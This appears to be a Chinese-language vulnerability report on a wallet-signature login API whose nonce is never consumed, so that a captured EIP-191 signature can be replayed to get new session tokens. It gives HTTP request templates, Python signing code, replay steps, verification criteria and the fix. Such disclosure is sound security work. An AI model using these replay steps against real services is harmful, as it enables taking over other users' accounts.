# 钱包签名登录 nonce 未消费 → EIP-191 签名无限重放

## 结论
`/app/login/doRegister` 在签名校验成功后既不消费也不轮换 nonce，且 uuid（邀请人）不在签名范围内。
同一份 `{address, signature}` 请求体可被无限次重放，每次都返回 success 并签发新的会话 token。
攻击者只要拿到某地址一次真实签名（自己的地址自签、或受害者历史登录流量中的签名），即可反复登录该地址。
唯一失效条件：受害者再次调用 `/app/login/register` 轮换 nonce。

## 前置
- 目标暴露 `/app/login/register`（下发 nonce）与 `/app/login/doRegister`（验签 + 签发 token）
- 自备可控私钥的 EVM 地址（eth_account），无需余额
- 首次注册需要一个已注册地址作为邀请人 uuid（链上公开合约 owner()、前端邀请列表等均可）
- 若要接管他人账户：需要该地址签出过一次的 signature（message 为当时的 nonce 原文）

## 复现步骤
1) 取 nonce
```
POST /app/login/register?address=<ADDR> HTTP/1.1
Host: <HOST>
Content-Type: application/json

{}
```
→ `{"success":true,"data":{"isRe":0,"nonce":"<NONCE>"}}`

2) EIP-191 personal_sign
```python
from eth_account import Account
from eth_account.messages import encode_defunct
acct = Account.from_key('<PRIVKEY>')
sig  = Account.sign_message(encode_defunct(text='<NONCE>'), acct.key).signature.hex()
```

3) 首次登录
```
POST /app/login/doRegister HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"address":"<ADDR>","signature":"0x<SIG>","uuid":"<已注册地址>"}
```
→ `{"success":true,"data":{"uid":<UID>,"account":"<ADDR>","token":"<TOKEN>"}}`

4) 重放（关键）
- 原样重放同一 body：仍 200 success，token 每次不同
- 去掉 uuid 或替换 uuid：仍 200 success
- 用重放得到的 token 调 `POST /app/users/findInfo`（`X-APP-TOKEN: <TOKEN>`，body `{}`）：返回该 address 的 uid/paddress，证明已以受害者身份登录

## 判据
| 观察 | 结论 |
|---|---|
| 同一 signature 连放 3 次全部成功 | nonce 未被消费，可无限重放 |
| uuid 缺省/替换成别的已注册地址仍成功 | uuid 不参与签名验证，不能篡改 paddress |
| 另用一把私钥对同一 nonce 签名 → 400 `Signature error.` | 验签与 address 绑定正确，排除签名伪造 |
| 重新 register 轮换 nonce 后旧签名 → 400 | 唯一失效条件，确认根因是 nonce 生命周期 |

## 失败常见原因
- 走本机代理 → 代理页/TLS 重置（假阴性）：curl 加 `--noproxy '*'`
- 消息原文带前缀/域名而自己重拼 → 400 Signature error.
- 地址未注册且 uuid 非法 → 首次注册失败：换一个公开已注册地址
- 已修复：doRegister 成功后 nonce 置空/轮换，或 uuid 纳入签名范围 → 重放 400